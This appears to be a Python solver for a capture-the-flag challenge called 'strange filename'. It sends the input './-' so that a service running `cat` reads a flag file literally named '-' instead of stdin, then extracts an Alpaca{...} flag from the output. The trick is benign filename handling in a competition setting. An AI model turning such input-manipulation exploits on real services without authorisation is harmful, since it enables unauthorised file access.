#!/usr/bin/env python3
# Solver for "strange filename". The service runs `cat <input>` (no shell) in /app.
# The flag lives in a file literally named "-" (Dockerfile: COPY flag.txt -).
# Plain "-" makes cat read stdin (the socket), so send "./-" to force the file path.
import os
import re
import sys

PAYLOAD = b"./-\n"
FLAG_RE = re.compile(rb"[^\r\n]*Alpaca\{[^}\r\n]*\}[^\r\n]*")


def main():
    os.write(1, PAYLOAD)
    buf = b""
    while True:
        chunk = os.read(0, 4096)
        if not chunk:
            break
        buf += chunk
    m = FLAG_RE.search(buf)
    if m:
        sys.stderr.write(m.group(0).decode(errors="replace").strip() + "\n")
        sys.stderr.flush()
    else:
        sys.stderr.write("flag not found in output\n")
        sys.stderr.flush()
        sys.stdout.write(buf.decode(errors="replace")[-2000:] + "\n")


if __name__ == "__main__":
    main()
